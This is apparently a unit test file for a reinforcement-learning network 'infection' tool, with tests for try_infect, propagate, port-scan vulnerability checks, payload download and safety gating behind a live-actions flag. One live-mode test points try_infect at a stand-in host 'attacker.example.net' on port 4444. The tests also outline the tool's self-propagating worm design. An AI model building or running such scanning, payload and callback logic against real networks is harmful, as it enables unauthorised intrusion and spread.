import subprocess
import sys
import tempfile
import unittest
import urllib.error
import urllib.request
from pathlib import Path
from unittest.mock import patch

import main


class FakeResponse:
    def __init__(self, body=b'', headers=None, url='https://example.com/payload.sh'):
        self.body = body
        self.headers = headers or {}
        self.url = url

    def getheader(self, name, default=None):
        return self.headers.get(name, default)

    def geturl(self):
        return self.url

    def read(self, size=-1):
        return self.body[:size] if size >= 0 else self.body

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


class TestConfigSideEffects(unittest.TestCase):

    def test_importing_main_does_not_create_log_file(self):
        repo_root = str(Path(__file__).parent.parent)
        with tempfile.TemporaryDirectory() as tmpdir:
            result = subprocess.run(
                [sys.executable, '-c', f'import sys; sys.path.insert(0, {repo_root!r}); import main'],
                cwd=tmpdir, check=False, capture_output=True, text=True
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertFalse((Path(tmpdir) / 'dbe.log').exists())

    def test_setup_logging_falls_back_on_invalid_level(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            log_file = str(Path(tmpdir) / 'test.log')
            data = {'logging': {'level': 'NOT_A_LEVEL', 'file': log_file}}
            with patch.object(main.config, 'data', data):
                main.config.setup_logging()
            self.assertEqual(main.logging.getLogger().level, main.logging.INFO)

    def test_defaults_match_bundled_config(self):
        bundled = Path(__file__).parent.parent / 'config.yaml'
        expected = main.yaml.safe_load(bundled.read_text())
        defaults = main.Config(config_path='/nonexistent/config.yaml').data
        self.assertEqual(defaults, expected)


class TestDownloadPayload(unittest.TestCase):

    @patch('main.urllib.request.build_opener')
    def test_download_payload_uses_timeout_and_returns_text(self, build_opener):
        build_opener.return_value.open.return_value = FakeResponse(b'print("ok")', {'Content-Length': '11'})

        result = main.download_payload('https://example.com/payload.sh', max_size=100)

        self.assertEqual(result, 'print("ok")')
        self.assertIsNotNone(build_opener.return_value.open.call_args.kwargs.get('timeout'))

    @patch('main.urllib.request.build_opener')
    def test_download_payload_rejects_oversize_body_without_header(self, build_opener):
        build_opener.return_value.open.return_value = FakeResponse(b'x' * 20, {})

        with self.assertRaises(ValueError):
            main.download_payload('https://example.com/payload.sh', max_size=10)

    @patch('main.urllib.request.build_opener')
    def test_download_payload_rejects_malformed_content_length(self, build_opener):
        build_opener.return_value.open.return_value = FakeResponse(b'ok', {'Content-Length': 'not-a-number'})

        with self.assertRaises(ValueError):
            main.download_payload('https://example.com/payload.sh', max_size=10)

    @patch('main.urllib.request.build_opener')
    def test_download_payload_rejects_invalid_utf8(self, build_opener):
        build_opener.return_value.open.return_value = FakeResponse(b'\xff\xfe', {'Content-Length': '2'})

        with self.assertRaises(ValueError):
            main.download_payload('https://example.com/payload.sh', max_size=10)

    def test_download_payload_rejects_invalid_url_without_exiting(self):
        with self.assertRaises(ValueError):
            main.download_payload('ftp://example.com/payload.sh')

    def test_download_payload_rejects_disallowed_redirect(self):
        req = urllib.request.Request('https://example.com/payload.sh')
        handler = main.PayloadRedirectHandler()

        with self.assertRaises(urllib.error.URLError):
            handler.redirect_request(req, None, 302, 'Found', {}, 'file:///etc/passwd')


class FakeHost:
    def __init__(self, state, ports):
        self._state = state
        self._ports = ports

    def state(self):
        return self._state

    def all_protocols(self):
        return list(self._ports)

    def __getitem__(self, proto):
        return self._ports[proto]


class FakePortScanner:
    def __init__(self, hosts=None):
        self.hosts = hosts or {}
        self.arguments = None
        self.scanned_hosts = None

    def scan(self, hosts, arguments):
        self.scanned_hosts = hosts
        self.arguments = arguments

    def all_hosts(self):
        return list(self.hosts)

    def __getitem__(self, host):
        return self.hosts[host]


class TestSafeSimulation(unittest.TestCase):

    def setUp(self):
        self.original = (
            main.ALLOW_LIVE_ACTIONS, main.REMOTE_SERVER, main.PORT,
            main.MAX_SCAN_WORKERS, main.PAYLOAD
        )

    def tearDown(self):
        (main.ALLOW_LIVE_ACTIONS, main.REMOTE_SERVER, main.PORT,
         main.MAX_SCAN_WORKERS, main.PAYLOAD) = self.original

    @patch('main.subprocess.run')
    def test_try_infect_is_simulated_without_live_opt_in(self, run):
        main.ALLOW_LIVE_ACTIONS = False

        self.assertTrue(main.try_infect('192.168.1.1'))
        run.assert_not_called()

    @patch('main.subprocess.run')
    def test_try_infect_rejects_invalid_ip(self, run):
        main.ALLOW_LIVE_ACTIONS = True

        self.assertFalse(main.try_infect('not-an-ip'))
        run.assert_not_called()

    @patch('main.subprocess.run')
    def test_try_infect_refuses_default_remote_server_in_live_mode(self, run):
        main.ALLOW_LIVE_ACTIONS = True
        main.REMOTE_SERVER = 'example.com'

        self.assertFalse(main.try_infect('192.168.1.1'))
        run.assert_not_called()

    @patch('main.subprocess.run')
    def test_try_infect_live_uses_configured_target_and_timeout(self, run):
        main.ALLOW_LIVE_ACTIONS = True
        main.REMOTE_SERVER = 'attacker.example.net'
        main.PORT = 4444
        run.return_value.returncode = 0

        self.assertTrue(main.try_infect('192.168.1.1'))
        self.assertEqual(run.call_args.args[0][3:], ['attacker.example.net', '4444'])
        self.assertEqual(run.call_args.kwargs['timeout'], main.CONNECTION_TIMEOUT)

    @patch('main.is_vulnerable')
    @patch('main.nmap.PortScanner')
    def test_propagate_is_simulated_without_live_opt_in(self, scanner, vulnerable):
        main.ALLOW_LIVE_ACTIONS = False

        self.assertTrue(main.propagate(['192.168.1.1']))
        scanner.assert_not_called()
        vulnerable.assert_not_called()

    @patch('main.is_vulnerable', return_value=False)
    def test_propagate_bounds_scan_workers(self, _vulnerable):
        main.ALLOW_LIVE_ACTIONS = True
        main.MAX_SCAN_WORKERS = 2
        seen = []
        real_executor = main.ThreadPoolExecutor

        class RecordingExecutor(real_executor):
            def __init__(self, max_workers=None):
                seen.append(max_workers)
                super().__init__(max_workers=max_workers)

        targets = [f'192.168.1.{i}' for i in range(1, 10)]
        with patch('main.ThreadPoolExecutor', RecordingExecutor):
            self.assertFalse(main.propagate(targets))

        self.assertEqual(seen, [2])

    @patch('main.nmap.PortScanner')
    def test_is_vulnerable_requires_open_port_not_just_up(self, port_scanner):
        port_scanner.return_value = FakePortScanner({
            '192.168.1.1': FakeHost('up', {'tcp': {22: {'state': 'closed'}}})
        })

        self.assertFalse(main.is_vulnerable('192.168.1.1'))

    @patch('main.nmap.PortScanner')
    def test_is_vulnerable_detects_open_port_with_timeout(self, port_scanner):
        port_scanner.return_value = FakePortScanner({
            '192.168.1.1': FakeHost('up', {'tcp': {22: {'state': 'open'}}})
        })

        self.assertTrue(main.is_vulnerable('192.168.1.1'))
        self.assertIn('--host-timeout', port_scanner.return_value.arguments)

    @patch('main.nmap.PortScanner')
    def test_is_vulnerable_rejects_invalid_ip(self, port_scanner):
        self.assertFalse(main.is_vulnerable('not-an-ip'))
        port_scanner.assert_not_called()


class TestCurriculumTargets(unittest.TestCase):

    def test_expands_small_ipv4_cidr(self):
        self.assertEqual(
            main.curriculum_learning_setup(['192.168.1.0/30']),
            ['192.168.1.1', '192.168.1.2']
        )

    def test_rejects_oversized_cidr(self):
        with self.assertRaises(SystemExit):
            main.curriculum_learning_setup(['10.0.0.0/8'])

    def test_sorts_ipv4_and_ipv6_numerically(self):
        self.assertEqual(
            main.curriculum_learning_setup(['192.168.1.10', '192.168.1.2', '2001:db8::1', '::1']),
            ['192.168.1.2', '192.168.1.10', '::1', '2001:db8::1']
        )

    def test_normalizes_ipv6_and_deduplicates(self):
        self.assertEqual(
            main.curriculum_learning_setup(['2001:0db8::0001', '2001:db8::1']),
            ['2001:db8::1']
        )


class TestQTablePersistence(unittest.TestCase):

    def test_save_and_load_roundtrip_with_restricted_permissions(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            path = str(Path(tmpdir) / 'q.json')
            q_table = {main.State('192.168.1.1', 3): {action: float(action) for action in main.action_map}}

            main.save_q_table(q_table, path)

            self.assertEqual(main.load_q_table(path), q_table)
            self.assertEqual(Path(path).stat().st_mode & 0o777, 0o600)

    def test_load_q_table_rejects_corrupt_json(self):
        with tempfile.NamedTemporaryFile('w', suffix='.json', delete=False) as f:
            f.write('{not json')
            path = f.name
        try:
            self.assertEqual(main.load_q_table(path), {})
        finally:
            Path(path).unlink()

    def test_load_q_table_rejects_malformed_state_key(self):
        with tempfile.NamedTemporaryFile('w', suffix='.json', delete=False) as f:
            f.write('{"not_an_ip_0": {"0": 1.0}}')
            path = f.name
        try:
            self.assertEqual(main.load_q_table(path), {})
        finally:
            Path(path).unlink()

    def test_load_q_table_rejects_unknown_action(self):
        with tempfile.NamedTemporaryFile('w', suffix='.json', delete=False) as f:
            f.write('{"192.168.1.1_0": {"999": 1.0}}')
            path = f.name
        try:
            self.assertEqual(main.load_q_table(path), {})
        finally:
            Path(path).unlink()

    def test_save_q_table_does_not_leave_partial_file(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            path = str(Path(tmpdir) / 'q.json')
            with patch('main.json.dump', side_effect=OSError('write failed')):
                main.save_q_table({main.State('192.168.1.1', 0): {0: 1.0}}, path)

            self.assertEqual(list(Path(tmpdir).iterdir()), [])


class TestHardening(unittest.TestCase):

    def setUp(self):
        self.original_live = main.ALLOW_LIVE_ACTIONS
        self.original_server = main.REMOTE_SERVER
        self.original_port = main.PORT

    def tearDown(self):
        main.ALLOW_LIVE_ACTIONS = self.original_live
        main.REMOTE_SERVER = self.original_server
        main.PORT = self.original_port

    @patch('main.finalize_training')
    @patch('main.train_episode', side_effect=lambda q, ips, ep, p: q)
    @patch('main.setup_training', return_value=({}, ['192.168.1.1']))
    def test_quoted_false_in_config_does_not_enable_live_actions(self, _setup, _train, _finalize):
        with patch.dict(main.config.data, {'simulation': {'allow_live_actions': 'false'}}):
            with patch('main.MAX_EPISODES', 0):
                main.main(
                    ['192.168.1.1'], 'custom.example.net', 4444,
                    'https://example.com/payload.sh', save_model=False
                )

        self.assertFalse(main.ALLOW_LIVE_ACTIONS)

    @patch('main.urllib.request.build_opener')
    def test_download_payload_wraps_mid_body_oserror(self, build_opener):
        response = FakeResponse(b'x' * 10, {'Content-Length': '10'})
        response.read = lambda _size: (_ for _ in ()).throw(TimeoutError('connection reset'))
        build_opener.return_value.open.return_value = response

        with self.assertRaises(ValueError):
            main.download_payload('https://example.com/payload.sh', max_size=100)

    @patch('main.urllib.request.build_opener')
    def test_download_payload_rejects_declared_oversize(self, build_opener):
        build_opener.return_value.open.return_value = FakeResponse(b'x' * 10, {'Content-Length': '100'})

        with self.assertRaises(ValueError):
            main.download_payload('https://example.com/payload.sh', max_size=10)

    @patch('main.urllib.request.build_opener')
    def test_download_payload_rejects_invalid_timeout_config(self, build_opener):
        with patch.dict(main.config.data, {'network': {'connection_timeout': 'bad'}}):
            with self.assertRaises(ValueError):
                main.download_payload('https://example.com/payload.sh', max_size=10)
        build_opener.assert_not_called()

    @patch('main.urllib.request.build_opener')
    def test_download_payload_rejects_nonfinite_timeout_config(self, build_opener):
        with patch.dict(main.config.data, {'network': {'connection_timeout': float('inf')}}):
            with self.assertRaises(ValueError):
                main.download_payload('https://example.com/payload.sh', max_size=10)
        build_opener.assert_not_called()

    def test_download_payload_rejects_https_to_http_redirect(self):
        req = urllib.request.Request('https://example.com/payload.sh')

        with self.assertRaises(urllib.error.URLError):
            main.PayloadRedirectHandler().redirect_request(
                req, None, 302, 'Found', {}, 'http://example.com/payload.sh'
            )

    def test_expand_targets_enforces_total_host_budget(self):
        self.assertEqual(
            main.expand_targets(['192.168.1.0/30', '192.168.2.0/30'], max_hosts=3),
            ['192.168.1.1', '192.168.1.2']
        )

    def test_load_q_table_rejects_incomplete_action_map(self):
        with tempfile.NamedTemporaryFile('w', suffix='.json', delete=False) as f:
            f.write('{"192.168.1.1_0": {"0": 1.0}}')
            path = f.name
        try:
            self.assertEqual(main.load_q_table(path), {})
        finally:
            Path(path).unlink()


if __name__ == '__main__':
    unittest.main()
